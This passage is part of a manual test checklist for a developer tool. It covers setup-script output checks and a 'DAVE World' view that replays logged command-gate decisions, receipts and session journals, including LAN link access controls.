| T3 | `./setup.sh --integrations`, enter a Redmine URL and project | The connector's packages download after the questions; with Redmine blank, nothing downloads | ☐ |
| T4 | `node scripts/setup-report.mjs > report.txt` | Plain text, no colour codes, same rows | ☐ |
| T5 | Run `./setup.sh` in a normal terminal | Banner and a greeting first, then a progress bar and a one-line reason for every step; a spinner while Node, pi, uv, the fetch server or the Redmine packages install; prompts start with a cyan `?`; a failed install shows the end of its output | ☐ |
| T6 | `NO_COLOR=1 ./setup.sh`, or pipe it through `cat` | Same words, no colour codes, no spinner (a plain `…` line instead) | ☐ |

## Y. DAVE World (roadmap #49)

Use DAVE for a few calls first (an allowed command, one you answer, one that is blocked), so there is something to see.

| # | Do this | Expect | Done |
|---|---|---|---|
| Y1 | `/dave-world soft-open` or `/dave world` | Dark workshop on this machine with the current project's save point and session journal | ☐ |
| Y2 | Record evidence through DAVE, then select **Refresh** | The new receipt appears with its recorded source | ☐ |
| Y3 | Select a different session | Its recorded decisions appear, or the journal explains there's no audit history for it | ☐ |
| Y4 | Select a call and step through the Gatehouse | Each gate shows its reason, including who settled the call and who was skipped | ☐ |
| Y5 | Play a call with multiple consultations | The packet moves through each consulted gate and stops at the end of the replay | ☐ |
| Y6 | Enable reduced motion and select a call | The play button is hidden. Step controls and reasons remain available | ☐ |
| Y7 | `/dave-world open`, then follow a link from another device on the same private IPv4 subnet | The full link opens that project's workshop. The URL without its key cannot load project data | ☐ |
| Y8 | Switch from LAN to `soft-open`, then run `/dave-world close` | The old LAN link stops working on switch. The local link stops working on close | ☐ |
| Y9 | Turn off Guard auditing, use DAVE, and refresh | The page shows existing history with no new Guard decisions | ☐ |
| Y10 | Use a narrow window and keyboard navigation | The layout fits and the journal, replay, and receipts can all be read and operated | ☐ |
